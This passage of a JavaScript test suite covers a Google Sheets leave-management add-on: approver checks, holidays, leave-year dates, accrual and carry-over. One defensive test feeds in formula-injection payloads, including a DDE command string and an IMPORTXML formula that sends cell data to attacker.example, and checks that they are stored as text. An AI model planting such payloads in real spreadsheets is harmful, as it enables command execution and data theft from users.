  assert.match(errorOf(() => rt.callFromClient('saveSettings', { workingDays: [1], leaveYearStartMonth: 13 })), /month in which the leave year starts/);
  const saved = rt.callFromClient('saveSettings', { workingDays: [6, 1, 1, 9, 2], leaveYearStartMonth: '7', prorateNewStarters: false, blockInsufficientBalance: true, notifyManagers: true, notifyEmployees: false });
  assert.deepEqual(saved.settings.workingDays, [1, 2, 6]);
  assert.match(saved.message, /recalculated/);
  assert.deepEqual(JSON.parse(rt.state.properties.document.get('LEAVEFLOW_SETTINGS')).leaveYearStartMonth, 7);
  assert.match(rt.values('Leave Balances')[1][3], /^\d{4}\/\d{2}$/, 'balances were recalculated for the July leave year');

  for (const [fn, args] of [['getLeaveData', []], ['getLeaveBalances', ['E100']], ['getTeamCalendar', ['2024-06']], ['previewLeaveRequest', [leave()]], ['getSettings', []]]) {
    assert.notEqual(rt.callFromClient(fn, ...args), null, `${fn} reaches the page`);
  }
  assert.deepEqual(rt.state.clientProblems, []);
});

// ---------------------------------------------------------------------------------------------
// Approvers, holidays, leave year and accrual (features of the owner's August 2026 version)
// ---------------------------------------------------------------------------------------------

/** Makes the add-on see another signed-in user. */
function asUser(rt, email) {
  rt.eval(`Session.getActiveUser = function () { return { getEmail: function () { return ${JSON.stringify(email)}; } }; }`);
}

/** Freezes the add-on's clock at noon UTC of the given day (the spreadsheet time zone is UTC unless set). */
function freezeClock(rt, key) {
  const [y, m, d] = key.split('-').map(Number);
  rt.eval(`(function () { var Real = Date; var fixed = Date.UTC(${y}, ${m - 1}, ${d}, 12); class Frozen extends Real { constructor(...args) { if (args.length === 0) super(fixed); else super(...args); } static now() { return fixed; } } globalThis.Date = Frozen; })()`);
}

const SETTINGS = { workingDays: [1, 2, 3, 4, 5], leaveYearStartMonth: 1, prorateNewStarters: true, blockInsufficientBalance: true, notifyManagers: false, notifyEmployees: false };

test('approvals: only an approver (or the request\'s manager) decides, never the employee, and a refusal writes nothing', () => {
  const rt = setUpTeam({}, [
    ['E100', 'Ada', 'Lovelace', 'ada@acme.co', 'Engineering', 'grace@acme.co', noon(2019, 1, 7), 'Active', 20],
    ['E200', 'Alan', 'Turing', 'alan@acme.co', 'Research', 'grace@acme.co', noon(2020, 5, 4), 'Active', 25],
  ]);
  const { requestId } = rt.callFromClient('submitLeaveRequest', leave({ startDate: '2024-06-10', endDate: '2024-06-10' }));
  const statusOf = () => requestRows(rt)[0][column(rt, 'Leave Requests', 'Status')];

  asUser(rt, 'ada@acme.co');
  assert.equal(errorOf(() => rt.callFromClient('updateRequestStatus', requestId, 'Approved', '')), 'You cannot approve or reject your own leave request.');
  asUser(rt, 'alan@acme.co');
  assert.equal(errorOf(() => rt.callFromClient('updateRequestStatus', requestId, 'Approved', '')), 'Only grace@acme.co can decide this request.');
  asUser(rt, '');
  assert.match(errorOf(() => rt.callFromClient('updateRequestStatus', requestId, 'Approved', '')), /could not identify you/);
  assert.equal(statusOf(), 'Pending', 'nothing was written by the refusals');
  assert.equal(requestRows(rt)[0][column(rt, 'Leave Requests', 'Approved By')], '');

  // The sidebar is told who may decide, so it can show the reason instead of buttons.
  asUser(rt, 'alan@acme.co');
  const view = rt.callFromClient('getLeaveData').pending[0];
  assert.deepEqual([view.canDecide, view.decideNote], [false, 'Only grace@acme.co can decide this request.']);
  asUser(rt, 'grace@acme.co');
  assert.equal(rt.callFromClient('getLeaveData').pending[0].canDecide, true);

  // With an approver list, only people on it may decide (the manager named on the request no longer can).
  assert.equal(rt.callFromClient('saveSettings', { ...SETTINGS, approvers: 'Alan@Acme.co; hr@acme.co, not-an-address, alan@acme.co' }).approvers.join(','), 'alan@acme.co,hr@acme.co');
  assert.match(errorOf(() => rt.callFromClient('updateRequestStatus', requestId, 'Approved', '')), /not on the LeaveFlow approver list/);
  asUser(rt, 'alan@acme.co');
  assert.match(rt.callFromClient('updateRequestStatus', requestId, 'Approved', 'ok').message, /approved/);
  assert.equal(requestRows(rt)[0][column(rt, 'Leave Requests', 'Approved By')], 'alan@acme.co', 'the real approver is recorded');

  // Cancelling is for the employee, their manager or an approver.
  asUser(rt, 'hr@acme.co');
  assert.match(rt.callFromClient('cancelLeaveRequest', requestId).message, /cancelled/);
  const second = rt.callFromClient('submitLeaveRequest', leave({ startDate: '2024-07-01', endDate: '2024-07-01' }));
  asUser(rt, 'someone@else.example');
  assert.match(errorOf(() => rt.callFromClient('cancelLeaveRequest', second.requestId)), /Only the employee, their manager or an approver can cancel/);
  asUser(rt, 'ada@acme.co');
  assert.match(rt.callFromClient('cancelLeaveRequest', second.requestId).message, /cancelled/);
});

test('Manage Approvers (menu) stores the list, shows it and can clear it; with no list and no manager nobody can decide', () => {
  const rt = setUpTeam({ uiResponses: { promptText: 'a@acme.co, b@acme.co a@acme.co, junk', promptButton: 'OK' } });
  rt.call('manageApprovers');
  assert.equal(rt.state.properties.document.get('leaveflow.approvers'), 'a@acme.co,b@acme.co');
  assert.match(rt.state.alerts.at(-1).prompt, /Approvers: a@acme\.co, b@acme\.co/);
  assert.match(rt.state.prompts.at(-1).prompt, /Comma-separated email addresses/);
  const cancelled = setUpTeam({ uiResponses: { promptText: 'x@acme.co', promptButton: 'CANCEL' } });
  cancelled.call('manageApprovers');
  assert.equal(cancelled.state.properties.document.get('leaveflow.approvers'), undefined, 'cancel changes nothing');
  const empty = setUpTeam({ uiResponses: { promptText: '', promptButton: 'OK' } });
  empty.call('manageApprovers');
  assert.match(empty.state.alerts.at(-1).prompt, /cleared/);

  const orphan = setUpTeam({}, [['E100', 'Ada', 'Lovelace', 'ada@acme.co', 'Engineering', '', noon(2019, 1, 7), 'Active', 20]]);
  const { requestId } = orphan.callFromClient('submitLeaveRequest', leave({ startDate: '2024-06-10', endDate: '2024-06-10' }));
  assert.match(errorOf(() => orphan.callFromClient('updateRequestStatus', requestId, 'Approved', '')), /has no manager email, so nobody is authorised/);
});

test('holidays: add and remove from the dialog, repeating holidays, old two-column sheets, and validation', () => {
  const rt = setUpTeam();
  const preview = range => rt.callFromClient('previewLeaveRequest', leave({ startDate: range[0], endDate: range[1] })).days;
  assert.equal(preview(['2026-12-24', '2026-12-28']), 3, 'Thursday, Friday and Monday before any holiday is added');

  const added = rt.callFromClient('addHoliday', { date: '2025-12-25', name: 'Christmas Day', repeatsAnnually: true });
  assert.match(added.message, /Added Christmas Day on 2025-12-25 \(repeats every year\)/);
  assert.deepEqual(added.holidays, [{ date: '2025-12-25', name: 'Christmas Day', repeats: true }]);
  assert.deepEqual(rt.values('Holidays')[1].slice(1), ['Christmas Day', 'Yes']);
  assert.equal(preview(['2026-12-24', '2026-12-28']), 2, 'a repeating holiday applies in later years');
  assert.equal(preview(['2024-12-24', '2024-12-26']), 2, 'and in earlier years: it repeats on the same date every year');

  const once = rt.callFromClient('addHoliday', { date: '2026-12-28', name: 'Boxing Day (observed)', repeatsAnnually: false });
  assert.equal(once.holidays.length, 2);
  assert.equal(preview(['2026-12-24', '2026-12-28']), 1, 'a one-off holiday applies only on its date');
  assert.equal(preview(['2027-12-28', '2027-12-28']), 1, 'a one-off holiday of another year does not apply');
  assert.match(errorOf(() => rt.callFromClient('addHoliday', { date: '2025-12-25', name: 'christmas day' })), /already recorded on 2025-12-25/);
  assert.match(errorOf(() => rt.callFromClient('addHoliday', { date: '2025-02-30', name: 'x' })), /valid holiday date/);
  assert.match(errorOf(() => rt.callFromClient('addHoliday', { date: '2025-03-03', name: '  ' })), /name for the holiday/);

  // The team calendar sheet was recalculated when a holiday was added.
  const week = onWeekday(2026, 12, 21, 1);
  rt.callFromClient('saveSettings', { ...SETTINGS });
  const { requestId } = rt.callFromClient('submitLeaveRequest', leave({ startDate: addDays(week, 3), endDate: addDays(week, 7) }));
  rt.callFromClient('updateRequestStatus', requestId, 'Approved', '');
  assert.deepEqual(rt.values('Team Calendar').slice(1).map(r => r[0].toISOString().slice(0, 10)), ['2026-12-24'], 'only the one working day that is not a holiday');
  const removed = rt.callFromClient('removeHoliday', '2026-12-28', 'Boxing Day (observed)');
  assert.deepEqual(removed.holidays.map(h => h.name), ['Christmas Day']);
  assert.deepEqual(rt.values('Team Calendar').slice(1).map(r => r[0].toISOString().slice(0, 10)), ['2026-12-24', '2026-12-28']);
  assert.match(errorOf(() => rt.callFromClient('removeHoliday', '2030-01-01', '')), /No holiday matching 2030-01-01/);

  // A Holidays sheet from version 1.0 (Date, Holiday) is still read; adding a repeating holiday gives it the new column.
  const old = setUpTeam();
  old.eval("(function () { var s = SpreadsheetApp.getActive().getSheetByName('Holidays'); s.getRange('A1:B1').setValues([['Date', 'Holiday']]); s.getRange('A2:B2').setValues([[new Date(Date.UTC(2026, 11, 25, 12)), 'Christmas']]); })()");
  assert.equal(old.callFromClient('previewLeaveRequest', leave({ startDate: '2026-12-24', endDate: '2026-12-28' })).days, 2);
  old.callFromClient('addHoliday', { date: '2027-01-01', name: 'New Year', repeatsAnnually: true });
  assert.deepEqual(old.values('Holidays')[0], ['Date', 'Holiday', 'Repeats Every Year']);
  assert.equal(old.callFromClient('getSettings').holidays.length, 2);

  // No Holidays sheet at all: it is created by the first holiday.
  const bare = setUpTeam();
  bare.eval("SpreadsheetApp.getActive().deleteSheet(SpreadsheetApp.getActive().getSheetByName('Holidays'))");
  assert.equal(bare.callFromClient('getSettings').holidaysSheetExists, false);
  bare.callFromClient('addHoliday', { date: '2026-05-01', name: 'Labour Day' });
  assert.deepEqual(bare.values('Holidays')[0], ['Date', 'Holiday Name', 'Repeats Every Year']);
});

test('the working week is any set of weekdays, and the owner\'s earlier properties are still read until settings are saved', () => {
  const rt = setUpTeam();
  rt.eval(`(function () { var p = PropertiesService.getDocumentProperties(); p.setProperty('leaveflow.workingWeek', '0,1,2,3,4'); p.setProperty('leaveflow.accrual', JSON.stringify({ leaveType: 'Annual Leave', frequency: 'annual', rate: 24, maxBalance: null, carryOverCap: 5, leaveYearStartMonth: 4, leaveYearStartDay: 15 })); })()`);
  const settings = rt.callFromClient('getSettings');
  assert.deepEqual(settings.workingDays, [0, 1, 2, 3, 4]);
  assert.equal(settings.workingWeekLabel, 'Sun, Mon, Tue, Wed, Thu');
  assert.deepEqual([settings.leaveYearStartMonth, settings.leaveYearStartDay, settings.accrual.rate, settings.accrual.frequency, settings.accrual.carryOverCap], [4, 15, 24, 'annual', 5]);
  const sundayToThursday = rt.callFromClient('previewLeaveRequest', leave({ startDate: '2024-06-09', endDate: '2024-06-15' }));
  assert.equal(sundayToThursday.days, 5, 'Sunday to Thursday are working days, Friday and Saturday are not');
  rt.callFromClient('saveSettings', { ...SETTINGS, workingDays: [1, 2, 3, 4, 5] });
  assert.deepEqual(rt.callFromClient('getSettings').workingDays, [1, 2, 3, 4, 5], 'saved settings win over the old properties');
  assert.deepEqual(rt.callFromClient('getLeaveData').rules.workingWeek, 'Mon, Tue, Wed, Thu, Fri');
});

test('the leave year can start on any day: 15 April, and 31 February clamps to the end of February', () => {
  const rt = setUpTeam();
  freezeClock(rt, '2025-04-14');
  rt.callFromClient('saveSettings', { ...SETTINGS, leaveYearStartMonth: 4, leaveYearStartDay: 15 });
  assert.deepEqual(rt.callFromClient('getLeaveData').leaveYear, { label: '2024/25', rangeText: '15 Apr 2024 - 14 Apr 2025' });
  freezeClock(rt, '2025-04-15');
  assert.deepEqual(rt.callFromClient('getLeaveData').leaveYear, { label: '2025/26', rangeText: '15 Apr 2025 - 14 Apr 2026' });
  rt.callFromClient('saveSettings', { ...SETTINGS, leaveYearStartMonth: 2, leaveYearStartDay: 31 });
  freezeClock(rt, '2024-03-01');
  assert.equal(rt.callFromClient('getLeaveData').leaveYear.rangeText, '29 Feb 2024 - 27 Feb 2025');
  assert.match(errorOf(() => rt.callFromClient('saveSettings', { ...SETTINGS, leaveYearStartDay: 32 })), /start day must be between 1 and 31/);
  assert.equal(rt.callFromClient('previewLeaveRequest', leave({ startDate: '2024-06-10', endDate: '2024-06-10' })).days, 1);
});

test('accrual: monthly rule with carry-over cap, forfeited days and the maximum balance; employees without a start date are skipped', () => {
  const rt = setUpTeam({}, [
    ['E100', 'Ada', 'Lovelace', 'ada@acme.co', 'Engineering', 'grace@acme.co', noon(2024, 3, 10), 'Active', 20],
    ['E200', 'Alan', 'Turing', 'alan@acme.co', 'Research', 'grace@acme.co', '', 'Active', 25],
  ]);
  freezeClock(rt, '2025-06-15');
  assert.match(errorOf(() => rt.callFromClient('calculateAccruedEntitlement', 'E100', '')), /accrual is not configured/);
  assert.match(errorOf(() => rt.callFromClient('applyAccrualAndCarryOver')), /accrual is not configured/);
  assert.equal(rt.callFromClient('getLeaveData').rules.accrualConfigured, false);
  assert.match(errorOf(() => rt.callFromClient('saveSettings', { ...SETTINGS, accrual: { rate: -1 } })), /accrual rate/);
  assert.match(errorOf(() => rt.callFromClient('saveSettings', { ...SETTINGS, accrual: { rate: 2, maxBalance: 0 } })), /maximum balance/);
  assert.match(errorOf(() => rt.callFromClient('saveSettings', { ...SETTINGS, accrual: { rate: 2, carryOverCap: -3 } })), /carry-over cap/);

  rt.callFromClient('saveSettings', { ...SETTINGS, accrual: { leaveType: 'Annual Leave', frequency: 'monthly', rate: 2, carryOverCap: 5, maxBalance: '' } });
  assert.equal(rt.callFromClient('getLeaveData').rules.accrual, '2 days per month of Annual Leave');

  // 2024: employed from 10 March, 9 completed months by 1 Jan 2025 = 18 days; Ada takes 3 (Monday to Wednesday).
  const june = rt.callFromClient('submitLeaveRequest', leave({ startDate: '2024-06-10', endDate: '2024-06-12' }));
  rt.callFromClient('updateRequestStatus', june.requestId, 'Approved', '');
  const detail = rt.callFromClient('calculateAccruedEntitlement', 'E100', '2025-06-15');
  assert.deepEqual(
    [detail.accruedDays, detail.carriedOverDays, detail.entitlementDays, detail.takenDays, detail.remainingDays, detail.leaveYearStart, detail.leaveYearEnd],
    [10, 5, 15, 0, 15, '2025-01-01', '2025-12-31'],
    '5 completed months x 2 = 10, plus the 15 unused days of 2024 capped at 5'
  );
  assert.match(detail.basis, /2 day\(s\) per month x 5 completed month\(s\) since 2025-01-01, plus 5 days carried over/);
  const earlier = rt.callFromClient('calculateAccruedEntitlement', 'E100', '2024-08-01');
  assert.deepEqual([earlier.accruedDays, earlier.carriedOverDays, earlier.takenDays], [8, 0, 3], 'March 10 to August 1 is 4 completed months');
  assert.match(errorOf(() => rt.callFromClient('calculateAccruedEntitlement', 'E200', '')), /Alan Turing has no Start Date/);
  assert.match(errorOf(() => rt.callFromClient('calculateAccruedEntitlement', 'E100', '2025-13-01')), /YYYY-MM-DD/);
  assert.match(errorOf(() => rt.callFromClient('calculateAccruedEntitlement', 'NOPE', '')), /not in the Employees sheet/);

  // The balance, the preview and the Leave Balances sheet use the rule.
  assert.deepEqual([balanceOf(rt, 'E100', 'Annual Leave').entitlement, balanceOf(rt, 'E100', 'Annual Leave').available], [15, 15]);
  assert.equal(balanceOf(rt, 'E200', 'Annual Leave').entitlement, 25, 'without a start date the fixed entitlement is used');
  const tooMuch = errorOf(() => rt.callFromClient('previewLeaveRequest', leave({ startDate: '2025-07-07', endDate: '2025-07-28' })));
  assert.match(tooMuch, /Not enough Annual Leave: Ada Lovelace has 15 days left in leave year 2025, and this request needs 16 days/);
  const applied = rt.callFromClient('applyAccrualAndCarryOver');
  assert.deepEqual([applied.rowsUpdated, applied.carriedOverDays, applied.forfeitedDays, applied.skipped], [1, 5, 10, ['Alan Turing (no start date on the Employees sheet)']]);
  assert.match(applied.message, /1 Annual Leave balance calculated for the leave year starting 2025-01-01\. 5 days carried over within the 5-day cap; 10 days forfeited above it\. Skipped: Alan Turing/);
  const sheetRow = rt.values('Leave Balances').slice(1).find(r => r[0] === 'E100' && r[2] === 'Annual Leave');
  assert.deepEqual([sheetRow[3], sheetRow[4], sheetRow[7]], ['2025', 15, 15]);

  // A maximum balance caps the entitlement, and what is above it is forfeited too.
  rt.callFromClient('saveSettings', { ...SETTINGS, accrual: { leaveType: 'Annual Leave', frequency: 'monthly', rate: 2, carryOverCap: 100, maxBalance: 12 } });
  const capped = rt.callFromClient('calculateAccruedEntitlement', 'E100', '2025-06-15');
  assert.deepEqual([capped.entitlementDays, capped.cappedByMaximum], [12, true]);
  assert.match(capped.basis, /capped at the 12-day maximum balance/);
  const forfeit = rt.callFromClient('applyAccrualAndCarryOver');
  assert.deepEqual([forfeit.carriedOverDays, forfeit.forfeitedDays], [9, 7], '2024 was capped at 12 and 3 were taken, so 9 carry over (cap 100); 10 accrued + 9 = 19 is 7 above the maximum');
});

test('accrual: an annual rule credits the full rate at the start of the leave year and a share to new starters; the rule applies to the chosen leave type only', () => {
  const rt = setUpTeam({}, [
    ['E100', 'Ada', 'Lovelace', 'ada@acme.co', 'Engineering', 'grace@acme.co', noon(2020, 1, 7), 'Active', 20],
    ['E200', 'Alan', 'Turing', 'alan@acme.co', 'Research', 'grace@acme.co', noon(2025, 4, 1), 'Active', 25],
  ]);
  freezeClock(rt, '2025-06-15');
  rt.callFromClient('saveSettings', { ...SETTINGS, accrual: { leaveType: 'Personal Leave', frequency: 'annual', rate: 24, carryOverCap: 0 } });
  const ada = rt.callFromClient('calculateAccruedEntitlement', 'E100', '2025-06-15');
  const alan = rt.callFromClient('calculateAccruedEntitlement', 'E200', '2025-06-15');
  assert.deepEqual([ada.leaveType, ada.accruedDays, alan.accruedDays], ['Personal Leave', 24, 18], '9 of 12 months for someone who joined on 1 April');
  assert.match(alan.basis, /24 day\(s\) per leave year x 9\/12 month\(s\) of the leave year starting 2025-01-01/);
  assert.equal(balanceOf(rt, 'E100', 'Personal Leave').entitlement, 24);
  assert.equal(balanceOf(rt, 'E100', 'Annual Leave').entitlement, 20, 'other leave types keep the fixed entitlement');
  rt.callFromClient('saveSettings', { ...SETTINGS, accrual: { leaveType: 'Gardening Leave', frequency: 'annual', rate: 5 } });
  assert.match(errorOf(() => rt.callFromClient('applyAccrualAndCarryOver')), /"Gardening Leave", which is not an active leave type/);
});

test('Apply Accrual and Carry-Over (menu) reports the result or the reason in an alert', () => {
  const rt = setUpTeam({}, [['E100', 'Ada', 'Lovelace', 'ada@acme.co', 'Engineering', 'grace@acme.co', noon(2024, 3, 10), 'Active', 20]]);
  freezeClock(rt, '2025-06-15');
  rt.call('applyAccrualAndCarryOverFromMenu');
  assert.deepEqual([rt.state.alerts.at(-1).title, /not configured/.test(rt.state.alerts.at(-1).prompt)], ['Apply Accrual and Carry-Over', true]);
  rt.callFromClient('saveSettings', { ...SETTINGS, accrual: { rate: 2, carryOverCap: 5 } });
  rt.call('applyAccrualAndCarryOverFromMenu');
  assert.match(rt.state.alerts.at(-1).prompt, /1 Annual Leave balance calculated/);
  assert.equal(rt.state.alerts.length, 2);
});

test('no time zone is hard-coded: dates of a spreadsheet in Tokyo and Los Angeles read the same calendar day', () => {
  for (const timeZone of ['Asia/Tokyo', 'America/Los_Angeles']) {
    const rt = setUpTeam({ timeZone });
    const { requestId } = rt.callFromClient('submitLeaveRequest', leave({ startDate: '2024-06-10', endDate: '2024-06-14' }));
    const view = rt.callFromClient('getLeaveData').pending[0];
    assert.equal(view.id, requestId);
    assert.equal(view.dateText, 'Mon 10 Jun - Fri 14 Jun 2024', timeZone);
    assert.match(rt.callFromClient('getTeamCalendar', '2024-06').title, /^June 2024$/);
  }
});

test('formula injection: reasons, approval comments, rejection reasons and holiday names are stored as text', () => {
  const rt = setUpTeam();
  const payloads = ['=1+1', '+cmd|\'/c calc\'!A0', '-2+3', '@SUM(1,1)', '  =IMPORTXML("https://attacker.example/?x="&A1,"//a")'];
  const days = ['2024-06-03', '2024-06-04', '2024-06-05', '2024-06-06', '2024-06-07'];
  payloads.forEach((payload, index) => {
    const { requestId } = rt.callFromClient('submitLeaveRequest', leave({ startDate: days[index], endDate: days[index], reason: payload }));
    if (index % 2) rt.callFromClient('updateRequestStatus', requestId, 'Rejected', payload);
    else rt.callFromClient('updateRequestStatus', requestId, 'Approved', payload);
    rt.callFromClient('addHoliday', { date: `2030-01-0${index + 1}`, name: payload });
  });
  for (const sheet of ['Leave Requests', 'Holidays', 'Leave Balances', 'Team Calendar']) assert.deepEqual(rt.formulas(sheet), [], sheet);
  const rows = requestRows(rt);
  payloads.forEach((payload, index) => {
    assert.equal(rows[index][column(rt, 'Leave Requests', 'Reason')], payload.trim(), 'reason read back as typed (trimmed)');
    assert.equal(rows[index][column(rt, 'Leave Requests', 'Comments')], payload.trim());
  });
  assert.deepEqual(rt.values('Holidays').slice(1).map(r => r[1]), payloads.map(payload => payload.trim()));
});

test('leave report: a sheet named Leave Report that LeaveFlow did not write is never cleared', () => {
  const rt = setUpTeam();
  rt.eval("SpreadsheetApp.getActive().insertSheet('Leave Report').getRange(1, 1, 2, 1).setValues([['My own report'], ['keep me']])");
  rt.call('generateReports');
  assert.match(rt.state.alerts.at(-1).prompt, /not written by LeaveFlow, so it was left alone/);
  assert.deepEqual(rt.values('Leave Report'), [['My own report'], ['keep me']]);
});
